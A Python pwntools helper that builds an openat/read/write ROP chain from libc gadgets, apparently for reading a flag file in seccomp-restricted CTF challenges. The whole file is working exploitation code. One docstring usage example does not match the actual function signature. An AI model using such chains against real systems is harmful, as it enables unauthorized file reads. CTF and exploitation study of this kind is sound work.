#!/usr/bin/env python3
"""
orw_rop.py — build an open/read/write ROP chain for a seccomp'd challenge.

Import it from your exploit once you have a libc base and a writable buffer:

    from orw_rop import orw_chain
    chain, tail = orw_chain(libc, buf, path=b"flag.txt", path_addr=<where path lives>)
    payload = p64(fake_rbp) + chain + tail     # tail is the path string; place it right after

If you don't know path_addr yet (common when the chain sits at a stack slot you
control), pass path_at_end=True and the helper appends the string after the chain
and points RSI at it automatically — you tell it the address the chain starts at.

    chain = orw_chain_at(libc, buf, chain_addr=rop_ret, path=b"flag.txt")

Design notes baked in:
  * uses openat(AT_FDCWD, path, O_RDONLY) — the seccomp'd `openat` variant CTFs allow,
    not legacy open().
  * gadgets come from ROPgadget (real disassembly). NEVER naive byte-scan for
    single-byte pops like `pop rdx` (\\x5a\\xc3) — those match mid-instruction and
    hand you a non-gadget address. `pop rdx` is often only available as the
    `pop rdx ; pop rbx ; ret` variant in modern libc; handled here (extra 0 for rbx).
  * syscall;ret is byte-scanned only as a last resort (its 3-byte 0f 05 c3 is
    specific enough to be safe).
"""
from pwn import p64, ELF
import re, subprocess, shutil

AT_FDCWD = 0xFFFFFFFFFFFFFF9C
O_RDONLY = 0

# exact aligned-gadget text (as ROPgadget prints it) -> name
_WANT = {
    "rdi":     "pop rdi ; ret",
    "rsi":     "pop rsi ; ret",
    "rdx":     "pop rdx ; ret",
    "rax":     "pop rax ; ret",
    "rcx":     "pop rcx ; ret",
    "rdx_rbx": "pop rdx ; pop rbx ; ret",
    "syscall": "syscall ; ret",
    "ret":     "ret",
    "leave":   "leave ; ret",
}


def _ropgadget(path):
    """Return {text: file_offset} of aligned gadgets via ROPgadget."""
    exe = shutil.which("ROPgadget")
    if not exe:
        return {}
    try:
        out = subprocess.run([exe, "--binary", path], capture_output=True,
                             timeout=120).stdout.decode(errors="replace")
    except Exception:
        return {}
    found = {}
    for line in out.splitlines():
        m = re.match(r"^(0x[0-9a-f]+) : (.+)$", line.strip())
        if m:
            found.setdefault(m.group(2), int(m.group(1), 16))   # first (lowest) addr
    return found


def gadgets(libc):
    """Resolve the standard gadget set as RUNTIME addresses (libc.address + off).

    Uses ROPgadget's real disassembly. Missing entries are None so callers can
    fall back (e.g. rdx -> rdx_rbx). syscall;ret is byte-scanned if absent.
    """
    base = libc.address
    table = _ropgadget(libc.path)
    g = {}
    for name, text in _WANT.items():
        off = table.get(text)
        g[name] = base + off if off is not None else None
    if g["syscall"] is None:                       # 0f 05 c3 is specific -> safe to scan
        m = re.search(b"\x0f\x05\xc3", open(libc.path, "rb").read())
        g["syscall"] = base + m.start() if m else None
    return g


def _set_rdx(g, val):
    # prefer clean pop rdx; fall back to the common `pop rdx ; pop rbx ; ret`
    if g.get("rdx"):
        return p64(g["rdx"]) + p64(val)
    assert g.get("rdx_rbx"), "no pop rdx gadget (clean or rdx;rbx) found"
    return p64(g["rdx_rbx"]) + p64(val) + p64(0)


def orw_chain(libc, buf, path_addr, fd=3, nbytes=0x100, out_fd=1):
    """
    Build openat->read->write, with the path string already placed at path_addr.
    Returns bytes (the chain only). RSI for read/write points at `buf`.
    """
    g = gadgets(libc)
    for k in ("rdi", "rsi", "rax", "syscall"):
        assert g[k], f"missing gadget: {k}"
    c = b""
    c += p64(g["rdi"]) + p64(AT_FDCWD)
    c += p64(g["rsi"]) + p64(path_addr)
    c += _set_rdx(g, O_RDONLY)
    c += p64(g["rax"]) + p64(257) + p64(g["syscall"])         # openat
    c += p64(g["rdi"]) + p64(fd)
    c += p64(g["rsi"]) + p64(buf)
    c += _set_rdx(g, nbytes)
    c += p64(g["rax"]) + p64(0) + p64(g["syscall"])           # read
    c += p64(g["rdi"]) + p64(out_fd)
    c += p64(g["rsi"]) + p64(buf)
    c += _set_rdx(g, nbytes)
    c += p64(g["rax"]) + p64(1) + p64(g["syscall"])           # write
    return c


def orw_chain_at(libc, buf, chain_addr, path=b"flag.txt", fd=3, nbytes=0x100, out_fd=1):
    """
    Build the chain AND append the path string, pointing RSI(openat) at it.
    `chain_addr` = the address where the returned bytes will start executing
    (i.e. the saved-return slot the CPU pops first).
    Returns the full bytes: [chain][path\\0].
    """
    # First pass with a placeholder to learn the chain length.
    probe = orw_chain(libc, buf, path_addr=0, fd=fd, nbytes=nbytes, out_fd=out_fd)
    path_addr = chain_addr + len(probe)
    chain = orw_chain(libc, buf, path_addr=path_addr, fd=fd, nbytes=nbytes, out_fd=out_fd)
    return chain + path + b"\x00"


if __name__ == "__main__":
    # smoke test / gadget dump
    import sys
    libc = ELF(sys.argv[1] if len(sys.argv) > 1 else "./libc.so.6", checksec=False)
    libc.address = 0x7f0000000000
    g = gadgets(libc)
    for k, v in g.items():
        print(f"{k:10} {v and hex(v)}")
    print("chain len:", len(orw_chain_at(libc, 0xdead000, 0xcafe000)))
